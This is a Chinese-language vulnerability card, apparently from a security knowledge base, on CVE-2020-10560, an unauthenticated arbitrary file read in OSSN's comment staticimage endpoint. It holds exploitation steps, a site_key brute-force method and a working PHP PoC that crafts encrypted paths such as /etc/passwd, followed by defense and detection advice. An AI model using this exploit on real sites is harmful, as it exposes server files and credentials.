---
id: web-php-ossn-staticimage-site-key-encrypted-path-file-read
title: OSSN staticimage 未认证预览接口：image 参数双重 base64 + Blowfish-ECB 解出路径，validate_filepath 只滤 ../ 与反斜杠，绝对路径直达 file_get_contents 任意文件读取（CVE-2020-10560）
type: scenario
domain: web
path: web/php
technique: ossn-staticimage-encrypted-path-file-get-contents-arbitrary-read
tags:
- php
- file-read
- path-traversal
- ossn
- cve-2020-10560
- file_get_contents
- unauth
- blowfish
cve:
- CVE-2020-10560
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: OSSN < 5.3（原文：5.3之前版本）
verification:
  verified_by: V1190
  verified_at: '2026-12-13T21:46:38+08:00'
  notes: 已对照原文全文与19张图片核对：staticimage双层base64与bf-ecb解密、validate_filepath只滤../可用绝对路径、未认证file_get_contents回显均一致；PoC已补空格补位步骤；affected_versions按原文5.3之前版本设置
url: /docs/web/php/web-php-ossn-staticimage-site-key-encrypted-path-file-read/
draft: false
kb_aliases:
- CVE-2020-10560
- OSSN 任意文件读取
- Open Source Social Network 文件读取
- ossn_com.php staticimage
- ossn_validate_filepath
- ossn_string_decrypt
- bf-ecb site_key
- comment/staticimage
---

## 一句话结论

OSSN（Open Source Social Network）5.3 之前版本的评论组件在 `/comment/staticimage` 路由中把 `image` 参数做两次 base64 解码后用 `site_key` 做 Blowfish-ECB 解密得到文件路径，`ossn_validate_filepath()` 只把反斜杠和 `../` 替换掉、并不拒绝绝对路径，随后 `is_file()` 通过就 `file_get_contents()` 原样回显；该接口不校验登录，任何未认证用户只要知道 `site_key`（由弱随机数生成，可离线枚举恢复）就能加密任意绝对路径构造参数，读取 Web 进程可读的任意文件（CVE-2020-10560）。

## 原理

- **路由与数据流**：`components/OssnComments/ossn_com.php` 的 `case 'staticimage'` 分支：
  `$image = base64_decode(input('image'));` → `$file = ossn_string_decrypt(base64_decode($image));` → `header('content-type: image/jpeg');` → `$file = rtrim(ossn_validate_filepath($file), '/');` → `if (is_file($file)) echo file_get_contents($file); else ossn_error_page();`。整个分支没有任何 `ossn_isLoggedIn()`/权限判断，未登录即可访问；输入是刚上传、尚未发布评论的图片预览地址，属于设计上对外公开的链接。
- **双层 base64 + Blowfish-ECB**：`image` 参数在 wire 上是 `base64( base64( ciphertext ) )`。`ossn_string_decrypt()` 在未显式传 key 时从 `ossn_site_settings('site_key')` 取站点密钥，经 `ossn_string_encrypt_key_cycled()` 循环扩展后执行 `openssl_decrypt($string, 'bf-ecb', $key, OPENSSL_RAW_DATA | OPENSSL_NO_PADDING)`。攻击者只要知道 `site_key`，就能用同一套算法把任意路径加密成合法参数；加密在这里只提供“路径保密”，不提供任何认证或完整性。
- **路径校验的缺口**：`ossn_validate_filepath($path)` 依次把 `\` 换成 `/`、把 `../` 替换成 `/`、用 `preg_replace('/([:])\/\//','$1/',$path)` 去掉冒号后的双斜杠（使 `scheme://` 形式的包装器失效）、`trim` 后 `rtrim` 掉 `\n\t\0\x0B` 并追加 `/`。它从未拒绝以 `/` 开头的绝对路径，因此 `/etc/passwd`、`/var/www/ossn/config.php` 或 Windows 的 `C:/...` 都能通过；随后 `rtrim(..., '/')` 去掉追加的斜杠，`is_file()` 成立即回显内容。
- **密钥为何可破**：`site_key` 由 `ossn_generate_site_secret()` 生成：`substr(md5('ossn' . rand()), 3, 8)`。`rand()` 不带参数时取值 `0..RAND_MAX`（Linux 2^31-1，Windows 32767），候选密钥至多 `RAND_MAX+1` 个；攻击者用自己上传图片的预览参数作密文样本，枚举 `rand()` 输出值生成候选 key 逐个解密，检查明文是否含临时目录特征 `tmp/photos` 即可确定真实 `site_key`。原文实例中数据库里的 `site_key` 为 8 位十六进制 `c1a725ed`，离线解出的明文为 `/var/www/ossn_data/tmp/photos/<时间戳>-<随机>.jpg`。
- **危害**：未认证任意文件读取，可读取数据库配置（拿到 DB 口令）、源码、日志、密钥与系统文件，为进一步的后台接管/数据库操作提供跳板；回显虽然声明 `Content-Type: image/jpeg`，但内容就是文件原文。
- **修复前的消息链**：上传图片未发布 → 预览链接（获得密文样本与已知明文特征）→ 恢复 `site_key` → 用站点自身加密函数构造任意路径密文 → 未认证接口读取。每一环都是应用自身功能，不需要脱壳或爆破登录。

## 触发条件

- OSSN 版本低于 5.3（原文标注“5.3 之前版本”，CVE-2020-10560）；
- 评论组件（OssnComments）启用（默认），`/comment/staticimage` 可访问，且站点允许未登录访客查看/上传评论图片预览（默认行为）；
- 攻击者能恢复或已获得 `site_key`：按弱随机生成式离线枚举（见关联卡）、数据库泄露、备份文件或配置文件读取；
- Web 进程对目标文件有读权限（站点配置、`/etc/passwd` 等通常满足）；`is_file()` 要求目标存在且为常规文件；
- 目标未设置会阻断的 `open_basedir`（`file_get_contents` 受其限制）。

## 利用步骤

1. 在任意帖子的评论框上传一张图片但不发布，抓取预览请求 `/comment/staticimage?image=<...>`；确认未登录状态下该链接同样返回图片，记下 `image` 参数（wire 值为不等长的双层 base64 密文）。
2. 恢复 `site_key`：按 `site_key = substr(md5('ossn' . rand()), 3, 8)` 枚举 `rand()` 输出值，对每个候选用 `bf-ecb` 解 `base64_decode(base64_decode(image))`，明文含 `tmp/photos` 即命中（详见关联的 PRNG 密钥枚举卡；Windows 目标仅 32768 个候选，Linux 约 21 亿，可离线并行）。
3. 用该 `site_key` 按 `ossn_string_encrypt` 的等价逻辑（循环扩展 key、`bf-ecb`、`RAW_DATA|NO_PADDING`）加密目标文件绝对路径，如 `/etc/passwd` 或站点 `config.php` 的绝对路径。
4. 把密文做两层 base64 后 URL 编码（`+`、`/`、`=` 需转义）填入 `image` 参数，请求 `/comment/staticimage?image=<...>`，响应体即文件内容。
5. 读取站点数据库配置获取凭据，进一步连数据库或接管后台（可选，按目标环境扩展）。

## PoC

```php
<?php
// 已知 site_key（由关联卡枚举恢复，例如 c1a725ed）
function cycle_key($k) { $out = ''; while (strlen($out) < 16) { $out .= $k; } return $out; }

$target = '/etc/passwd';                       // 目标绝对路径
$key    = cycle_key('c1a725ed');
$pad    = 16 - (strlen($target) % 16);         // 站点加密逻辑用空格补足 16 字节；解密侧 NO_PADDING 带回空格，validate_filepath 内 trim 去掉
$pt     = $target . str_repeat(' ', $pad);
$ct     = openssl_encrypt($pt, 'bf-ecb', $key, OPENSSL_RAW_DATA | OPENSSL_NO_PADDING);
$image  = base64_encode(base64_encode($ct));    // 与服务端双层 base64 对应
echo "http://target/comment/staticimage?image=" . urlencode($image) . "\n";
```

```text
# 未登录直接请求（返回体为文件内容，响应头仍是 image/jpeg）
GET /comment/staticimage?image=<urlencoded-double-base64> HTTP/1.1
Host: target

# 密文样本（评论上传未发布图片的预览链接）：/comment/staticimage?image=UiszT0RJYSto... 可公开访问
# 原文调试：用 c1a725ed 解出 /var/www/ossn_data/tmp/photos/1587103318-3a808f.jpg，验证 tmp/photos 特征
```

## 变体与关联

- 同类通用模式：PicHome textviewer 的 `src` 参数直接进 `file_get_contents`（[[web-php-pichome-textviewer-src-file-get-contents-arbitrary-read]]），无需密钥即可利用；本卡多了“密文参数 + 弱 site_key”一层，但正因密钥可枚举，实际门槛并未提高多少。其他 ThinkPHP 导入参数穿越读、Zentao base64 编辑读取等同属“路径未规范化即入文件函数”家族。
- 绝对路径绕过黑名单：`ossn_validate_filepath` 只删除 `../` 与反斜杠，任何以 `/` 开头的路径都能通过；同类“只滤 `../`”的校验都应尝试绝对路径与 `C:/`。
- 前置密钥恢复：[[crypto-prng-rand-output-space-enum-derived-secret-known-plaintext]]（枚举 `rand()` 输出 + `tmp/photos` 已知明文校验，原文两套公开工具即按此实现）。
- 变体：若 `site_key` 已从备份/数据库/配置泄露获得，可跳过枚举直接构造参数；若目标启用 `open_basedir`，读取范围被限制在允许目录内。
- 边界：升级到 5.3 及以上、`site_key` 轮换为 CSPRNG 生成、接口加登录校验、路径做白名单 + `realpath` 前缀检查后链断开；非默认路由（评论组件被禁用）时接口不存在。

## 检测与防御

- 防御：升级 OSSN 至 5.3+；`site_key` 改用 `random_bytes()` 等 CSPRNG 生成并定期轮换；`staticimage` 接口增加登录/权限校验，仅允许读取图片上传目录白名单内的文件，使用 `realpath()` + 前缀校验并拒绝绝对路径与 `..`；收紧 `open_basedir`，不要把任意文件内容直接 `echo` 给客户端。
- 检测：未登录访问 `/comment/staticimage` 且 `image` 参数长度异常、响应体文件头与 `image/jpeg` 不符（如 ELF/文本/PDF 魔数）；同一来源短时间内反复请求该接口读取不同路径；随后出现数据库配置被读取、异常登录等迹象。由于密钥枚举在本地离线进行，站点日志中通常只看到最终的少量读取请求，检测重点应放在“未认证预览接口被用于读取非图片文件”的行为上。
